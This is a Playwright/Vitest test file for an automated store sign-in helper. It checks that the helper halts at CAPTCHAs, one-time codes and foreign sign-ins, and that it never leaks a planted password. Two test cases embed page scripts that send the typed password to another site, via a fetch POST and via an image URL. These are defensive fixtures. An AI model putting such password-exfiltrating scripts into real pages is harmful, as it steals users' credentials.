import { type Browser, chromium, type Page } from "playwright";
import { afterAll, afterEach, beforeAll, describe, expect, it } from "vitest";
import { type RunningDemoStore, startDemoStore } from "../../../fixtures/demo-store/src/server.js";
import { type AccountValues, readAccount, signIn } from "../src/orders/sign-in.js";
import { createSiteScope } from "../src/safety/scope.js";
import { type Site, send, startSite } from "./test-servers.js";

// Spec 010, FR-082 and O-S10: the test account is typed on the store's own sign-in page, and it stops for a
// one-time code, a CAPTCHA, another site's sign-in, or anything else it cannot judge. The planted values below must
// reach no error text, no return value and no page that the test reads back.

const TIMEOUT = 30_000;
const NAMES = { user: "MEYAR_TEST_USER", password: "MEYAR_TEST_PASSWORD" } as const;
const PLANTED = { user: "planted.user@example.test", password: "planted-Password-5519" };
const WRONG = "planted-wrong-7733";
const ENV = { MEYAR_TEST_USER: PLANTED.user, MEYAR_TEST_PASSWORD: PLANTED.password };

let browser: Browser;
const closers: (() => Promise<void>)[] = [];

beforeAll(async () => {
  browser = await chromium.launch({ chromiumSandbox: false });
});

afterEach(async () => {
  for (const close of closers.splice(0)) await close();
});

afterAll(async () => {
  await browser.close();
});

function plantedAccount(): AccountValues {
  const read = readAccount(NAMES, ENV);
  if (!read.ok) throw new Error("the planted account is missing from the test environment");
  return read.account;
}

async function newPage(): Promise<Page> {
  const page = await browser.newPage();
  closers.push(() => page.context().close());
  page.setDefaultTimeout(4000);
  return page;
}

/** The demo store's sign-in page, with the planted account as its test account. */
async function storeSignIn(variants: readonly string[]): Promise<[RunningDemoStore, Page]> {
  const store = await startDemoStore({
    variants: ["sandbox", ...variants],
    sandbox: { account: { email: PLANTED.user, password: PLANTED.password } },
  });
  closers.push(() => store.close());
  const page = await newPage();
  await page.goto(`${store.address}/sandbox/sign-in`);
  return [store, page];
}

function documentOf(body: string): string {
  return `<!doctype html><html dir="rtl" lang="ar"><head><meta charset="utf-8"></head><body>${body}</body></html>`;
}

/** A small page of our own, for the cases the demo store does not have. */
async function localSite(body: string, answers: { after?: string } = {}): Promise<Site> {
  const site = await startSite((request, response) =>
    send(
      response,
      200,
      { "content-type": "text/html; charset=utf-8" },
      documentOf(request.method === "POST" ? (answers.after ?? body) : body),
    ),
  );
  closers.push(() => site.close());
  return site;
}

async function localPage(site: Site): Promise<Page> {
  const page = await newPage();
  await page.goto(site.origin);
  return page;
}

const SIGN_IN_FORM = (button = "دخول") =>
  `<form method="post" action=""><label>البريد <input type="email" name="email"></label>` +
  `<label>كلمة المرور <input type="password" name="password"></label>` +
  `<button type="submit">${button}</button></form>`;

/** A form with no method, as a script-built store has it: the page's own script sends what was typed. */
const SCRIPTED_FORM = (script: string) =>
  `${SIGN_IN_FORM().replace(' method="post"', "")}<script>
    document.querySelector("form").addEventListener("submit", (event) => {
      event.preventDefault();
      const sent = Object.fromEntries(new FormData(event.target));
      ${script}
    });</script>`;

const postsOf = (site: Site) => site.hits.filter((hit) => hit.method === "POST");

describe("readAccount", () => {
  it("returns both values when both named variables are set", () => {
    const read = readAccount(NAMES, ENV);
    expect(read).toEqual({ ok: true, account: PLANTED });
  });

  it("names a missing or empty variable by its name and never shows a value", () => {
    const read = readAccount(NAMES, { MEYAR_TEST_USER: "", MEYAR_TEST_PASSWORD: PLANTED.password });
    expect(read).toEqual({ ok: false, missing: ["MEYAR_TEST_USER"] });
    expect(JSON.stringify(read)).not.toContain(PLANTED.password);
    const none = readAccount(NAMES, {});
    expect(none).toEqual({ ok: false, missing: ["MEYAR_TEST_USER", "MEYAR_TEST_PASSWORD"] });
  });
});

describe("signIn on the demo store", () => {
  it(
    "signs in with the test account and types it once",
    async () => {
      const [store, page] = await storeSignIn([]);
      const result = await signIn(page, {
        scope: createSiteScope(store.address),
        account: plantedAccount(),
      });
      expect(result).toEqual({ ok: true });
      expect(store.state.sandbox.typed.password).toBe(1);
    },
    TIMEOUT,
  );

  it(
    "stops at a CAPTCHA before any password is typed",
    async () => {
      const [store, page] = await storeSignIn(["sign-in-captcha"]);
      const result = await signIn(page, {
        scope: createSiteScope(store.address),
        account: plantedAccount(),
      });
      expect(result).toEqual({ ok: false, why: "captcha" });
      expect(store.state.sandbox.typed.password).toBe(0);
    },
    TIMEOUT,
  );

  it(
    "stops at another site's sign-in before any password is typed",
    async () => {
      const [store, page] = await storeSignIn(["sign-in-elsewhere"]);
      const result = await signIn(page, {
        scope: createSiteScope(store.address),
        account: plantedAccount(),
      });
      expect(result).toEqual({ ok: false, why: "other_site" });
      expect(store.state.sandbox.typed.password).toBe(0);
    },
    TIMEOUT,
  );

  it(
    "stops at the one-time code page after the password is accepted",
    async () => {
      const [store, page] = await storeSignIn(["sign-in-code"]);
      const result = await signIn(page, {
        scope: createSiteScope(store.address),
        account: plantedAccount(),
      });
      expect(result).toEqual({ ok: false, why: "one_time_code" });
      expect(store.state.sandbox.typed.password).toBe(1);
    },
    TIMEOUT,
  );

  it(
    "reports a wrong password as not accepted, and shows neither value afterwards",
    async () => {
      const [store, page] = await storeSignIn([]);
      const account = { user: PLANTED.user, password: WRONG };
      const result = await signIn(page, { scope: createSiteScope(store.address), account });
      expect(result).toEqual({ ok: false, why: "not_accepted" });
      expect(JSON.stringify(result)).not.toContain(WRONG);
      expect(await page.content()).not.toContain(WRONG);
      expect(store.state.sandbox.typed.password).toBe(1);
    },
    TIMEOUT,
  );
});

describe("signIn on pages of our own", () => {
  it(
    "stops at a page with two forms before anything is typed",
    async () => {
      const site = await localSite(SIGN_IN_FORM() + SIGN_IN_FORM());
      const result = await signIn(await localPage(site), {
        scope: createSiteScope(site.origin),
        account: plantedAccount(),
      });
      expect(result).toEqual({ ok: false, why: "two_forms" });
      expect(postsOf(site)).toEqual([]);
    },
    TIMEOUT,
  );

  it(
    "finds the one form with a password beside a search form and a newsletter form",
    async () => {
      const site = await localSite(
        `<form action="/search"><input type="search" name="q"><button>بحث</button></form>` +
          SIGN_IN_FORM() +
          `<form method="post" action="/news"><input type="email"><button>اشترك</button></form>`,
        { after: "<p>أهلا</p>" },
      );
      const result = await signIn(await localPage(site), {
        scope: createSiteScope(site.origin),
        account: plantedAccount(),
      });
      expect(result).toEqual({ ok: true });
      expect(postsOf(site).map((hit) => hit.path)).toEqual(["/"]);
    },
    TIMEOUT,
  );

  it(
    "signs in by a form that the page's script sends, and waits for the answer",
    async () => {
      const site = await localSite(
        SCRIPTED_FORM(`fetch("/api/login", { method: "POST", body: JSON.stringify(sent) })
          .then(() => new Promise((done) => setTimeout(done, 600)))
          .then(() => { document.body.innerHTML = "<p>أهلا</p>"; });`),
      );
      const result = await signIn(await localPage(site), {
        scope: createSiteScope(site.origin),
        account: plantedAccount(),
      });
      expect(result).toEqual({ ok: true });
      expect(postsOf(site).map((hit) => hit.path)).toEqual(["/api/login"]);
    },
    TIMEOUT,
  );

  it(
    "does not call it signed in when the form only goes away while the page waits",
    async () => {
      const site = await localSite(
        SCRIPTED_FORM(`const form = document.querySelector("form"); form.style.display = "none";
          setTimeout(() => { form.style.display = ""; }, 400);`),
      );
      const result = await signIn(await localPage(site), {
        scope: createSiteScope(site.origin),
        account: plantedAccount(),
        timeoutMs: 2500,
      });
      expect(result).toEqual({ ok: false, why: "not_accepted" });
    },
    TIMEOUT,
  );

  it.each([
    [
      "in a body",
      `fetch(OTHER + "/collect", { method: "POST", mode: "no-cors", body: JSON.stringify(sent) });`,
    ],
    ["in an address", `new Image().src = OTHER + "/p?v=" + encodeURIComponent(sent.password);`],
  ])(
    "never lets the password reach another site %s",
    async (_where, script) => {
      const other = await localSite("<p>other</p>");
      const site = await localSite(
        SCRIPTED_FORM(script.replace("OTHER", JSON.stringify(other.origin))),
      );
      const result = await signIn(await localPage(site), {
        scope: createSiteScope(site.origin),
        account: plantedAccount(),
        timeoutMs: 4000,
      });
      expect(result).toEqual({ ok: false, why: "other_site" });
      expect(other.hits).toEqual([]);
    },
    TIMEOUT,
  );

  it(
    "never puts the password in the store's own address, when the page's script did not take the form",
    async () => {
      const site = await localSite(SIGN_IN_FORM().replace(' method="post"', ""));
      const result = await signIn(await localPage(site), {
        scope: createSiteScope(site.origin),
        account: plantedAccount(),
        timeoutMs: 4000,
      });
      expect(result).toEqual({ ok: false, why: "cannot_read" });
      expect(site.hits.map((hit) => hit.path).join(" ")).not.toContain("planted");
    },
    TIMEOUT,
  );

  it(
    "refuses a form that says it sends by GET",
    async () => {
      const site = await localSite(SIGN_IN_FORM().replace('method="post"', 'method="get"'));
      const result = await signIn(await localPage(site), {
        scope: createSiteScope(site.origin),
        account: plantedAccount(),
      });
      expect(result).toEqual({ ok: false, why: "no_form" });
    },
    TIMEOUT,
  );

  it.each([
    ["a label", "<label>كود التأكيد <input name='c'></label>"],
    ["its name", "<input name='otp'>"],
    [
      "one box for each digit",
      "<input maxlength='1'><input maxlength='1'><input maxlength='1'><input maxlength='1'>",
    ],
  ])(
    "knows a one-time code page by %s",
    async (_by, fields) => {
      const site = await localSite(SIGN_IN_FORM(), { after: fields });
      const result = await signIn(await localPage(site), {
        scope: createSiteScope(site.origin),
        account: plantedAccount(),
      });
      expect(result).toEqual({ ok: false, why: "one_time_code" });
    },
    TIMEOUT,
  );

  it(
    "stops at a page of another site before anything is typed",
    async () => {
      const store = await localSite("<p>store</p>");
      const foreign = await localSite(SIGN_IN_FORM());
      const result = await signIn(await localPage(foreign), {
        scope: createSiteScope(store.origin),
        account: plantedAccount(),
      });
      expect(result).toEqual({ ok: false, why: "other_site" });
      expect(postsOf(foreign)).toEqual([]);
    },
    TIMEOUT,
  );

  it(
    "stops at a page with no form",
    async () => {
      const site = await localSite("<p>no form here</p>");
      const result = await signIn(await localPage(site), {
        scope: createSiteScope(site.origin),
        account: plantedAccount(),
      });
      expect(result).toEqual({ ok: false, why: "no_form" });
    },
    TIMEOUT,
  );

  it(
    "never presses a control that has words for ordering, and sends nothing",
    async () => {
      const site = await localSite(SIGN_IN_FORM("اطلب الآن"));
      const result = await signIn(await localPage(site), {
        scope: createSiteScope(site.origin),
        account: plantedAccount(),
      });
      expect(result).toEqual({ ok: false, why: "cannot_read" });
      expect(postsOf(site)).toEqual([]);
    },
    TIMEOUT,
  );

  it(
    "a field that refuses the typing gives cannot_read, and no planted value reaches the result",
    async () => {
      const site = await localSite(
        `<form method="post"><input type="email" name="email">` +
          `<input type="password" name="password" readonly>` +
          `<button type="submit">دخول</button></form>`,
      );
      const page = await localPage(site);
      const result = await signIn(page, {
        scope: createSiteScope(site.origin),
        account: plantedAccount(),
        timeoutMs: 2000,
      });
      expect(result).toEqual({ ok: false, why: "cannot_read" });
      expect(JSON.stringify(result)).not.toContain(PLANTED.user);
      expect(JSON.stringify(result)).not.toContain(PLANTED.password);
      expect(postsOf(site)).toEqual([]);
    },
    TIMEOUT,
  );
});
